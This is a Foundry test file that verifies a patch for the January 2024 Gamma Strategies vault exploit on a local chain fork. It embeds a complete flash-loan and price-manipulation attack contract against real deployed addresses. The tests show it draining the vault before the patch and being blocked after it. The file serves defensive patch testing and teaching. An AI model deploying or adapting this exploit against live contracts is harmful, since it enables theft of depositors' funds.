// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "forge-std/Test.sol";

// Patch verification for the Gamma Strategies (Jan 2024) deposit-guard exploit.
//
// The fix (patch/fix.diff): Clearing.checkPriceChange() clamps the configured price-change
// threshold to MAX_PRICE_THRESHOLD = 102 (a 2% move from the TWAP, Gamma's intended setting).
// The vault's stored threshold of 200 (a -50% / +100% band, the misconfiguration named in
// Gamma's post-mortem) no longer applies. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-Gamma_exp --match-path test/Gamma_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IHypervisorLike {
    function getTotalAmounts() external view returns (uint256 total0, uint256 total1);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function withdraw(uint256 shares, address to, address from, uint256[4] memory minAmounts)
        external
        returns (uint256 amount0, uint256 amount1);
}

interface IUniProxyLike {
    function deposit(uint256 deposit0, uint256 deposit1, address to, address pos, uint256[4] memory minIn)
        external
        returns (uint256 shares);
    function getDepositAmount(address pos, address token, uint256 _deposit)
        external
        view
        returns (uint256 amountStart, uint256 amountEnd);
}

interface I {
    struct GlobalState {
        uint160 price;
        int24 tick;
        uint16 feeZto;
        uint16 feeOtz;
        uint16 timepointIndex;
        uint8 communityFeeToken0;
        uint8 communityFeeToken1;
        bool unlocked;
    }

    function globalState() external view returns (GlobalState memory);
    function approve(address, uint256) external payable returns (uint256);
    function flash(address, uint256, uint256, bytes memory) external payable;
    function balanceOf(address) external payable returns (uint256);
    function flashLoan(address, address[] memory, uint256[] memory, bytes memory) external payable;
    function deposit(uint256, uint256, address, address, uint256[4] memory) external payable returns (uint256);
    function transfer(address, uint256) external payable returns (uint256);
    function withdraw(uint256, address, address, uint256[4] memory) external payable;
    function withdraw(uint256) external payable;
    function swap(address, bool, int256, uint160, bytes memory) external payable;
}

address constant UNIPROXY = 0x1F1Ca4e8236CD13032653391dB7e9544a6ad123E;
address constant CLEARING = 0x1f7792eD527A399159583730017cdB5003D57f4F;
address constant ALGEBRA_POOL = 0x3AB5DD69950a948c55D1FBFb7500BF92B4Bd4C48;
address constant HYPERVISOR = 0x61A7b3dae70D943C6f2eA9ba4FfD2fEcc6AF15E4;
address constant WETH_USDT_POOL = 0x641C00A822e8b671738d32a431a4Fb6074E5c79d;
address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant WETH_USDCE_POOL = 0xC31E54c7a869B9FcBEcc14363CF510d1c41fa443;
address constant USDT = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
address constant USDCE = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;

/// The DeFiHackLabs attack from test/Gamma_exp.sol (ContractTest), moved into its own contract
/// so it can run against both versions. Same calls, same amounts, same price limits.
contract GammaAttacker {
    receive() external payable {}

    function run() external {
        I(USDT).approve(HYPERVISOR, type(uint256).max);
        I(USDCE).approve(HYPERVISOR, type(uint256).max);
        I(WETH_USDT_POOL).flash(address(this), 0, 3_000_000_000_000, "");
        I(WETH_USDCE_POOL).swap(
            address(this), false, int256(I(USDCE).balanceOf(address(this))), 4_526_582_309_038_291_990_822_582, ""
        );
        I(WETH).withdraw(I(WETH).balanceOf(address(this)));
    }

    function calculatePrice() internal view returns (uint160) {
        I.GlobalState memory gs = I(ALGEBRA_POOL).globalState();
        return (gs.price * 85_572) / 100_000;
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes memory) public {
        address[] memory arr01 = new address[](1);
        arr01[0] = USDCE;
        uint256[] memory arr02 = new uint256[](1);
        arr02[0] = 2_000_000_000_000;
        I(BALANCER).flashLoan(address(this), arr01, arr02, "x");
        I(ALGEBRA_POOL).swap(address(this), true, 473_259_664_738, calculatePrice(), "");
        I(USDT).transfer(WETH_USDT_POOL, 3_001_500_000_000);
    }

    function uniswapV3SwapCallback(int256, int256 amount1Delta, bytes memory) public {
        I(USDCE).transfer(WETH_USDCE_POOL, uint256(amount1Delta));
    }

    function algebraSwapCallback(int256 amount0Delta, int256 amount1Delta, bytes memory) public {
        if (amount0Delta > 0) I(USDT).transfer(ALGEBRA_POOL, uint256(amount0Delta));
        else I(USDCE).transfer(ALGEBRA_POOL, uint256(amount1Delta));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) public {
        uint256[4] memory emptyArr;
        for (uint256 i = 0; i < 15; i++) {
            I(ALGEBRA_POOL).swap(address(this), true, int256(I(USDT).balanceOf(address(this))), calculatePrice(), "");
            uint256 val = I(UNIPROXY).deposit(1, 300_000_000_000, address(this), HYPERVISOR, emptyArr);
            I(HYPERVISOR).withdraw(val, address(this), address(this), emptyArr);
            I(ALGEBRA_POOL).swap(
                address(this), false, int256(I(USDCE).balanceOf(address(this))), 83_949_998_135_706_271_822_084_553_181, ""
            );
            I(UNIPROXY).deposit(1, 1_000_000, address(this), HYPERVISOR, emptyArr);
        }
        I(ALGEBRA_POOL).swap(address(this), true, -int256(amounts[0] - I(USDCE).balanceOf(address(this))), calculatePrice(), "");
        I(USDCE).transfer(BALANCER, amounts[0]);
    }
}

contract GammaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1f7792ed527a399159583730017cdb5003d57f4f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 166_873_291);
        vm.label(CLEARING, "Clearing");
        vm.label(HYPERVISOR, "Hypervisor");
        vm.label(UNIPROXY, "UniProxy");
        // anvil_state.json lacks WETH's ERC20 state for the WETH/USDC.e pool (only proxy slots were
        // dumped), so the PoC's final USDC.e -> WETH swap fails with "TF". Restore it exactly as the
        // Playground config does: aeWETH _balances (slot 51) for the pool and _totalSupply (slot 53).
        vm.store(WETH, keccak256(abi.encode(WETH_USDCE_POOL, uint256(51))), bytes32(uint256(1_000_000 ether)));
        vm.store(WETH, bytes32(uint256(53)), bytes32(uint256(1_000_000 ether)));
    }

    function _applyPatch() internal {
        vm.etch(CLEARING, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The vault's total USDT / USDC.e (idle balances plus both positions, at the current pool price)
    /// and its share supply.
    function _vaultState() internal view returns (uint256 total0, uint256 total1, uint256 supply) {
        (total0, total1) = IHypervisorLike(HYPERVISOR).getTotalAmounts();
        supply = IHypervisorLike(HYPERVISOR).totalSupply();
    }

    /// Control: the unpatched Clearing lets the attack through and the vault is drained.
    function test_vulnerable_exploitDrainsVault() public {
        (uint256 t0, uint256 t1,) = _vaultState();
        // Clearing.positions(vault): word 8 of the returned tuple is the per-vault priceThreshold.
        (bool ok, bytes memory ret) = CLEARING.staticcall(abi.encodeWithSignature("positions(address)", HYPERVISOR));
        require(ok, "positions()");
        uint256 threshold;
        assembly { threshold := mload(add(ret, 288)) }
        assertEq(threshold, 200, "vault's stored price-change threshold: -50% / +100%");

        GammaAttacker attacker = new GammaAttacker();
        attacker.run();

        (uint256 a0, uint256 a1,) = _vaultState();
        emit log_named_decimal_uint("vulnerable: vault USDT before", t0, 6);
        emit log_named_decimal_uint("vulnerable: vault USDC.e before", t1, 6);
        emit log_named_decimal_uint("vulnerable: vault USDT after", a0, 6);
        emit log_named_decimal_uint("vulnerable: vault USDC.e after", a1, 6);
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        assertGt(address(attacker).balance, 200 ether, "attacker profits > 200 ETH");
        assertLt(a0 + a1, (t0 + t1) / 2, "vault lost more than half its value");
    }

    /// The patched Clearing: the same attack reverts on its first deposit; the vault is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 t0, uint256 t1, uint256 supply) = _vaultState();
        uint256 hypUsdt = IERC20Like(USDT).balanceOf(HYPERVISOR);
        uint256 hypUsdce = IERC20Like(USDCE).balanceOf(HYPERVISOR);

        GammaAttacker attacker = new GammaAttacker();
        vm.expectRevert(bytes("Price change Overflow"));
        attacker.run();

        (uint256 a0, uint256 a1, uint256 supplyAfter) = _vaultState();
        emit log_named_decimal_uint("patched: vault USDT", a0, 6);
        emit log_named_decimal_uint("patched: vault USDC.e", a1, 6);
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        assertEq(a0, t0, "vault USDT unchanged");
        assertEq(a1, t1, "vault USDC.e unchanged");
        assertEq(supplyAfter, supply, "no shares minted");
        assertEq(IERC20Like(USDT).balanceOf(HYPERVISOR), hypUsdt);
        assertEq(IERC20Like(USDCE).balanceOf(HYPERVISOR), hypUsdce);
        assertEq(address(attacker).balance, 0, "no ETH profit");
    }

    /// The patch keeps deposits working: at the undisturbed price an honest user deposits a
    /// ratio-matched amount through UniProxy, gets shares, and redeems them for ~what they put in.
    function test_patched_honestDepositAndWithdrawStillWork() public {
        _applyPatch();
        // anvil_state.json lacks Clearing's depositDelta / deltaScale slots (the attack never
        // reads them: at the skewed price total1 == 0 skips the ratio check). Restore the values
        // the live contract holds (1002 / 1000) so the ratio check can run for an honest deposit.
        vm.store(CLEARING, bytes32(uint256(4)), bytes32(uint256(1002)));
        vm.store(CLEARING, bytes32(uint256(5)), bytes32(uint256(1000)));

        address alice = makeAddr("alice");
        uint256 dep0 = 10_000e6; // 10,000 USDT
        (uint256 lo, uint256 hi) = IUniProxyLike(UNIPROXY).getDepositAmount(HYPERVISOR, USDT, dep0);
        uint256 dep1 = (lo + hi) / 2; // USDC.e inside the vault's ratio window
        deal(USDT, alice, dep0);
        deal(USDCE, alice, dep1);

        (,, uint256 supply) = _vaultState();
        vm.startPrank(alice);
        IERC20Like(USDT).approve(HYPERVISOR, type(uint256).max);
        IERC20Like(USDCE).approve(HYPERVISOR, type(uint256).max);
        uint256[4] memory minIn;
        uint256 shares = IUniProxyLike(UNIPROXY).deposit(dep0, dep1, alice, HYPERVISOR, minIn);
        assertGt(shares, 0, "shares minted");
        assertEq(IHypervisorLike(HYPERVISOR).totalSupply(), supply + shares);

        (uint256 out0, uint256 out1) = IHypervisorLike(HYPERVISOR).withdraw(shares, alice, alice, minIn);
        vm.stopPrank();

        emit log_named_decimal_uint("honest: deposited USDT", dep0, 6);
        emit log_named_decimal_uint("honest: deposited USDC.e", dep1, 6);
        emit log_named_uint("honest: shares", shares);
        emit log_named_decimal_uint("honest: withdrawn USDT", out0, 6);
        emit log_named_decimal_uint("honest: withdrawn USDC.e", out1, 6);
        // Both tokens are 6-decimal dollar stablecoins near 1:1; the round trip returns the value.
        assertApproxEqRel(out0 + out1, dep0 + dep1, 0.001e18, "round trip returns the deposit's value");
    }

    /// Any deposit made while the Algebra pool is skewed ~27% off its TWAP is rejected, whatever its
    /// size: the vault's stored threshold of 200 is treated as 102.
    function test_patched_skewedDepositRejectedEvenForSmallSize() public {
        _applyPatch();
        // Skew the Algebra pool the same way the attacker does (one swap, no Gamma call).
        GammaSkewer skewer = new GammaSkewer();
        deal(USDT, address(skewer), 3_000_000e6);
        skewer.skew();

        address alice = makeAddr("alice");
        deal(USDT, alice, 1);
        deal(USDCE, alice, 1_000e6);
        vm.startPrank(alice);
        IERC20Like(USDT).approve(HYPERVISOR, type(uint256).max);
        IERC20Like(USDCE).approve(HYPERVISOR, type(uint256).max);
        uint256[4] memory minIn;
        vm.expectRevert(bytes("Price change Overflow"));
        IUniProxyLike(UNIPROXY).deposit(1, 1_000e6, alice, HYPERVISOR, minIn);
        vm.stopPrank();
    }
}

/// Moves the Algebra pool's spot price exactly like the attacker's first loop swap.
contract GammaSkewer {
    function skew() external {
        I.GlobalState memory gs = I(ALGEBRA_POOL).globalState();
        I(ALGEBRA_POOL).swap(address(this), true, int256(IERC20Like(USDT).balanceOf(address(this))), (gs.price * 85_572) / 100_000, "");
    }

    function algebraSwapCallback(int256 amount0Delta, int256 amount1Delta, bytes memory) public {
        if (amount0Delta > 0) IERC20Like(USDT).transfer(ALGEBRA_POOL, uint256(amount0Delta));
        else IERC20Like(USDCE).transfer(ALGEBRA_POOL, uint256(amount1Delta));
    }
}
